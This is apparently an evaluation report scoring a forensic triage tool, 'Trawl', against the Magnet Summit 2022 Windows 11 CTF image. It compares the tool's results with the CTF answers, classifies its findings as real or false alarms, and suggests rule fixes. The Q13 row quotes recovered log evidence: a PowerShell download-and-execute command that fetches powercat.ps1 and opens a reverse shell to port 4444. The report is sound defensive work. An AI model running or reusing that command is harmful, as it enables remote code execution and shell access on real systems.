Steps found: 4 of 15 possible; false alarms: 9 of 23 strong findings.

# Magnet Summit 2022 Virtual CTF (Windows 11) — Trawl evaluation

> **Scope note:** All 15 questions in the published walkthrough are on-disk questions (none are memory-only or network-only), so the headline score is `4 of 15`. Of those 15, **4** concern Minecraft game logs/stats/world saves (`Q2`, `Q3`, `Q9`, `Q12`) and **2** require decrypting Microsoft Defender's quarantine vault (`Q14`, `Q15`). Restricting to the **9** non-game, non-vault system/security/browser questions (`Q1`, `Q4`, `Q5`, `Q6`, `Q7`, `Q8`, `Q10`, `Q11`, `Q13`), Trawl found **4**, had **4** in its records without raising a finding, and missed **1** (`Q6`, `ZeroTier\saved_networks.json`).

Tested with zero code or rule changes on branch `new-images` (identical to `main` commit `ae945581acfafec96ea4f317f624f833e54706fb`). Both `unimage.py` and `open.js` were run and the first score frozen at `C:\trawl-practice\magnet2022\first-score.txt` (`2026-12-26T21:20:53Z`) **before** fetching or reading the walkthrough.

## Dataset, source, and verified hashes

- **Source:** Digital Corpora (`https://digitalcorpora.s3.amazonaws.com/corpora/scenarios/magnet/2022%20CTF%20-%20Windows.zip`), Magnet Forensics Virtual CTF 2022 (created by Jordan Kimball, Dylan Navarro, Hayley Froio, Alayna Cash, Jessica Hyde).
- **Downloaded archive (outside repository at `C:\trawl-practice\magnet2022\2022_CTF_Windows.zip`):**
  - Size: **`37,725,211,173` bytes** (exact match to S3 `Content-Length`)
  - MD5: `b28ee46b0cd62165d82ae41ed852d3bf`
  - SHA-256: `7bdc654e8f4f84b914dde961ae858cda1e8fc5fc8ef0474facf317769acd5e3c`
- **Extracted disk image (`Laptop1Final.E01`–`.E18` + `Laptop1Final.info`, Guymager 0.8.13-1, 256 GB NVMe `LITEON CA1-8D256-HP`):**
  - Verified full-stream MD5 (per `Laptop1Final.info`): `a5a52c89ebd24b725a1bcd6462bf7670`
  - Verified full-stream SHA-256 (per `Laptop1Final.info`): `75b996efdc74be67f6cc12e115fa090de2fb05fb0ea27d336e22782a56a18d0a`
  - Individual segment MD5s: not generated (`CalcImageFileMD5 is off` in Guymager).
- **Walkthrough (fetched as untrusted data, after baseline freeze):** `https://variablebytes.blogspot.com/2022/05/magnet-summit-2022-virtual-ctf-windows.html` (all 15 Windows CTF questions and answers).
- **Safety & antivirus check:** This image contains real malware (including quarantined `xPSPLcEr.vbs` / `flWNZUu.vbs` and PowerShell/Meterpreter payloads). No executable, script, or quarantined file was opened, extracted, or run. Windows Defender real-time protection stayed enabled throughout; `Get-MpThreatDetection` and `Microsoft-Windows-Windows Defender/Operational` showed **0 blocks or detections** relating to this image.

## Frozen first-score summary (`ae945581acfafec96ea4f317f624f833e54706fb`)

- **Machine metadata (`ev.more.machine`):** `DESKTOP-SKPTDIO`, **Windows 11 Home Dev Insider (build `22543.1000`)**, installed `2022-02-04 07:05:47 UTC`, last shut down `2022-02-12 23:16:56 UTC`, registered owner `Patrick`, Remote Desktop **On (port 3389)**, Firewall Domain: on / Private: on / Public: off.
- **Time zone:** `Eastern Standard Time, UTC-05:00` (answers use UTC).
- **`unimage.py`:** `kept 1106 files; not kept: 2` (`hiberfil.sys`, `pagefile.sys`). On-disk unique file count: **1,105** (`$MFT` is counted twice by `unimage.py`).
- **`open.js`:** opened **1,105** files in **6.654 s** (`ev.files`: 1,104 evidence files + `$MFT` index; `ev.failed`: `[]`; `f.unread`: `[]`).
- **NTFS `$UsnJrnl:$J`:** `344,746` seen / `131,493` kept / `0` dropped (`2022-02-09 03:46:01` to `2022-02-12 23:39:59 UTC`).
- **Findings:** **174** total (**157** standing, **17** calm):
  - **Weight 3 standing:** **23** (**14** real, **9** false alarms, **0** cannot tell)
  - **Weight 3 calm:** **0**
  - **Notable weight 2:** `ev-powershell` ×33 (catches `powercat.ps1`, `goteem2.ps1`, Gzip/Base64 loaders), `temp-scripts` ×10 (`BMZBLBHU.ps1`, `gPqZTzGF.ps1`, `nhlkzBtJ.ps1`, `CIMmskaC.ps1`, `xPSPLcEr.vbs`, etc.), `odd-program` ×10 (`__PSScriptPolicyTest_*.ps1` in `Windows\Temp\`), `ev-installed` ×5 (ZeroTier), `ev-download-flagged` ×2 (`start.bat`, `paper-1.8.8-443.jar`).

## CTF questions comparison (15 of 15 on-disk)

| # | Question & answer | Status | Notes |
|---:|---|---|---|
| Q1 | Times Patrick got rickrolled (`dQw4w9WgXcQ`): **9** | **in the records but not a finding** | `browser` tool contains exact **9** Edge visits (`2022-02-11 01:18:20`–`01:19:02 UTC`). |
| Q2 | When `n30forever` mined diamonds: `2022-02-11 00:57 UTC` | **not there** | Stored in `Users\Patrick\Documents\Minecraft\logs\*.gz` (game logs not collected by Trawl). |
| Q3 | Wood blocks `n30forever` mined: **60** | **not there** | Stored in `Users\Patrick\Documents\Minecraft\world\stats\*.json` (game data not collected). |
| Q4 | ZeroTier version: **`1.8.4`** | **found** | `ev-installed` (w=2): `ZeroTier One 1.8.4, by ZeroTier, Inc.`; also `ev-download-tool` (w=3) for `ZeroTier One.msi`. |
| Q5 | Most frequented subreddit: **`r/stamps`** | **in the records but not a finding** | `browser` tool contains **4** `reddit.com/r/stamps` visits (`2022-02-04 02:03:34`–`37 UTC`, Edge) — the only subreddit in history. |
| Q6 | ZeroTier network name: **`pensive_joybubbles`** | **not there** | Stored in `Users\Patrick\AppData\Local\ZeroTier\saved_networks.json` (not collected). |
| Q7 | Windows build number: **`22543`** | **in the records but not a finding** | `ev.more.machine`: `Windows build: 22543.1000` (also `Windows 11 Home` correctly noted). |
| Q8 | SID that created `minecraftsteve`: **`S-1-5-18`** | **found** | `ev-account` (w=3) ×5 catches `minecraftsteve` created/enabled/reset/elevated (`2022-02-12 01:29:43`–`02:06:06`). Note: Trawl displays actor as `WORKGROUP\DESKTOP-SKPTDIO$` (`SubjectUserName`) rather than raw SID `S-1-5-18`. |
| Q9 | `n30forever` spawn coords: `226.56..., 71.5625, 200.30...` | **not there** | Stored in `Users\Patrick\Documents\Minecraft\logs\latest.log` (game data not collected). |
| Q10 | Suspicious console script: **`C:\Users\Patrick\lolololol\matrix.bat`** | **in the records but not a finding** | `$UsnJrnl` records `Created | matrix.bat | Users\Patrick\lolololol` at `2022-02-12 00:41:14 UTC`. |
| Q11 | Quarantined file spawned by `s...` (`sihost.exe`): **`xPSPLcEr.vbs`** | **found** | `ev-defender-found` (w=3) catches `TrojanDropper:VBS/Ploty.A` on `Users\Patrick\AppData\Local\Temp\xPSPLcEr.vbs` (`2022-02-12 01:47:58`, grouped with `flWNZUu.vbs`). Note: `evtx.js` drops `Process Name` (`sihost.exe`) when `Path` is populated, so `sihost` has **0** hits in `logs`. |
| Q12 | Offline Minecraft sign text: **`Stamp Lovers Only`** | **not there** | Stored inside `.mca` Anvil world save (`Survial-World7`, not collected). |
| Q13 | Backdoor download URL: **`192.168.191.253:8000/powercat.ps1`** | **found** | `ev-powershell` (w=2) captures `powershell.exe -c IEX(New-Object System.Net.WebClient).DownloadString('http://192.168.191.253:8000/powercat.ps1');powercat -c 192.168.191.253 -p 4444 -e cmd` from `Windows PowerShell.evtx` Event 400 (`2022-02-12 23:19:25`, plus encoded variants from `2022-02-10 00:06:34`), and `ev-defender-found` (w=3) flags `Backdoor:PowerShell/Powercat.A`. |
| Q14 | First function name in quarantined `xPSPLcEr.vbs`: **`qiZlDWBXp`** | **not there** | Inside encrypted Windows Defender quarantine vault (not collected/decrypted by Trawl; also real malware). |
| Q15 | COFF timestamp inside payload of `xPSPLcEr.vbs`: `2009/04/28 19:12:46` | **not there** | Same as Q14 — requires decrypting Defender quarantine vault. |

## Strong (weight 3) standing findings — 23 total

Summary: **14 real**, **9 false alarms**, **0 cannot tell**.

| # | When (UTC) | Rule | Target / Detail | Verdict | Reason |
|---:|---|---|---|---|---|
| 1 | `2022-02-12 01:29:43` | `ev-account` | `DESKTOP-SKPTDIO\minecraftsteve` created by `WORKGROUP\DESKTOP-SKPTDIO$` | **real** | CTF attacker persistence account (`S-1-5-18`). |
| 2 | `2022-02-12 01:29:43` | `ev-account` | `DESKTOP-SKPTDIO\minecraftsteve` enabled | **real** | Same attacker account creation sequence. |
| 3 | `2022-02-12 01:37:07` | `ev-account` | `minecraftsteve` added to `Builtin\Administrators` | **real** | Attacker privilege escalation. |
| 4 | `2022-02-12 01:37:18` | `ev-account` | `minecraftsteve` added to `Builtin\Remote Management Users` | **real** | Attacker WinRM persistence. |
| 5 | `2022-02-12 02:06:06` | `ev-account` | `DESKTOP-SKPTDIO\minecraftsteve` password reset | **real** | Attacker account modification. |
| 6 | `2022-02-12 02:17:18` | `ev-account` | `DESKTOP-SKPTDIO\Administrator` password reset | **real** | Attacker resetting built-in `Administrator` password via `SYSTEM`. |
| 7 | `2022-02-09 22:44:16` | `ev-defender-found` | `powershell.exe` — `Behavior:Win32/CapfetoxLDAP.E` (Remove) | **real** | Real CTF attack detection. |
| 8 | `2022-02-09 22:56:11` | `ev-defender-found` | `powershell.exe` — `VirTool:PowerShell/BypassAMSI` (Quarantine, `n=7`) | **real** | Real CTF attack detection. |
| 9 | `2022-02-11 23:01:43` | `ev-defender-found` | `powershell.exe` — `Backdoor:PowerShell/Powercat.A` (Quarantine, `n=7`) | **real** | Real CTF attack detection (Q13). |
| 10 | `2022-02-12 01:47:58` | `ev-defender-found` | `Users\Patrick\AppData\Local\Temp\xPSPLcEr.vbs` — `TrojanDropper:VBS/Ploty.A` (Quarantine, grouped with `flWNZUu.vbs`) | **real** | Real CTF malware detection (Q11). |
| 11 | `2022-02-12 04:30:12` | `ev-defender-found` | `Trojan:Win32/Meterpreter.A!!Meterpreter.gen!A` in memory | **real** | Real CTF attack detection. |
| 12 | `2022-02-12 04:30:15` | `ev-defender-found` | `SysWOW64\...\powershell.exe` & `explorer.exe` — `Behavior:Win32/Meterpreter.gen!A` (Remove) | **real** | Real CTF attack detection. |
| 13 | `2022-02-12 23:18:07` | `ev-defender-off` | `DisableRealtimeMonitoring` registry key set | **real** | Disabled 1 min after boot and ~1 min before `23:19:25` `powercat.ps1`, `23:19:46` `goteem2.ps1`, and `23:21:03` `nhlkzBtJ.ps1`. |
| 14 | `2022-02-12 23:18:08` | `ev-defender-off` | Defender real-time protection turned off (Event 5001) | **real** | Matching Event 5001 for #13 (5 earlier 5001 events also occurred on Feb 06, 09, 11, and 12). |
| 15 | `2022-02-06 07:14:04` | `ev-download-tool` | `Users\Patrick\Downloads\ZeroTier One.msi` (`download.zerotier.com`, 13.7 MB) | **false alarm** | Accurate detection of a VPN/overlay tool, but benign in the CTF scenario: Patrick installed ZeroTier on `2022-02-06` alongside `paper-1.8.8-443.jar` (`07:40`) and `jdk-8u181` (`07:36`) to host a Minecraft server. |
| 16 | `2022-02-12 23:17:09` | `ev-load-point` | `\SFAP.dll` in `SYSTEM\ControlSet001\Control\Lsa, Security Packages` | **false alarm** | Legitimate Microsoft Windows 11 Enhanced Phishing Protection LSA security package (`SFAP.dll` / `SFAPM.dll`), missing from Trawl's `PACKAGES` allowlist in `docs/evidence/registry.js`. |
| 17 | `2022-01-23 17:40:30` | `misplaced` | `Unknown path\services.exe` (`flags=b`, `731,744` bytes) | **false alarm** | Unresolvable/orphaned `$MFT` parent path (prior Windows build before `2022-02-04` Insider upgrade) treated as "outside Windows". |
| 18 | `2022-01-23 17:40:31` | `misplaced` | `Unknown path\rundll32.exe` (`flags=b`, `73,728` bytes) | **false alarm** | Same orphaned `$MFT` parent-path issue as #17. |
| 19 | `2022-01-23 17:40:35` | `misplaced` | `Unknown path\conhost.exe` (`flags=b`) | **false alarm** | Same orphaned `$MFT` parent-path issue as #17. |
| 20 | `2022-01-23 17:40:35` | `misplaced` | `Unknown path\csrss.exe` (`flags=b`, `33,440` bytes) | **false alarm** | Same orphaned `$MFT` parent-path issue as #17. |
| 21 | `2022-01-23 17:40:35` | `misplaced` | `Unknown path\dllhost.exe` (`flags=b`, `41,248` bytes) | **false alarm** | Same orphaned `$MFT` parent-path issue as #17. |
| 22 | `2022-01-23 17:40:35` | `misplaced` | `Unknown path\lsass.exe` (`flags=b`, `78,880` bytes) | **false alarm** | Same orphaned `$MFT` parent-path issue as #17. |
| 23 | `2022-01-23 17:40:35` | `misplaced` | `Unknown path\svchost.exe` (`flags=b`, `83,008` bytes) | **false alarm** | Same orphaned `$MFT` parent-path issue as #17. |

*Weight-3 calm:* **0**.

## Files not read or skipped

- **`ev.failed`:** `[]` (0 read errors).
- **`f.unread`:** `[]` (0 unread findings).
- **Skipped by `unimage.py` (`not kept: 2`):**
  - `hiberfil.sys` (`8,424,206,336` bytes, exceeds 1 GB cap)
  - `pagefile.sys` (`2,818,572,288` bytes, exceeds 1 GB cap)
- **Skipped by collector policy (`unimage.py`):** `-content`, `-secrets` (`SAM`/`SECURITY`), `-screens`, `config/security`.
- **Antivirus blocks/quarantines:** `0`.

## Up to five general suggestions (most useful first)

1. **Do not fire `misplaced` on `Unknown path\` entries from orphaned `$MFT` records.** On this upgraded Windows 11 laptop, **7 of 9** strong false alarms came from `services.exe`, `rundll32.exe`, `conhost.exe`, `csrss.exe`, `dllhost.exe`, `lsass.exe`, and `svchost.exe` whose parent record no longer resolved after the Insider build upgrade (`2022-01-23`). An unresolved parent path is not evidence that a system binary sits outside `C:\Windows\`; keep `misplaced` for resolved non-Windows paths only (or demote/annotate unresolved ones).
2. **Add Windows 11's `SFAP.dll` (and `SFAPM.dll`) to the LSA `Security Packages` allowlist in `docs/evidence/registry.js`.** `SFAP.dll` is a built-in Microsoft Windows 11 Enhanced Phishing Protection LSA package, not a credential-theft DLL; without it, every modern Windows 11 machine using Enhanced Phishing Protection gets a weight-3 `ev-load-point` false alarm.
3. **Preserve `Process Name` in Defender Events 1116/1117 even when `Path` is present.** In `docs/evidence/evtx.js`, `threat()` dropped `C:\Windows\System32\sihost.exe` from Event 1116 for `xPSPLcEr.vbs`, hiding which process spawned the malicious script (needed for Q11 and useful in every real intrusion).
4. **Show the raw `SubjectUserSid` when an account action uses `S-1-5-18` (SYSTEM).** On Q8, `Security.evtx` 4720 logged `S-1-5-18` creating `minecraftsteve`; displaying `WORKGROUP\DESKTOP-SKPTDIO$ (S-1-5-18)` lets investigators distinguish genuine machine-account actions from `SYSTEM` immediately.
5. **Calm `__PSScriptPolicyTest_*.ps1` (all 10 `odd-program` hits here too) and `Windows.old` Prefetch/installer artifacts.** Same `__PSScriptPolicyTest` noise seen on Server 2022 appeared on Windows 11 (10/10 `odd-program` findings). Similarly, `Windows.old\Windows\Prefetch\WEVTUTIL.EXE` / `REGSVR32.EXE` and `Windows.old\...\LogiBoltInstallerUI.exe` added stale pre-upgrade weight-2 findings.
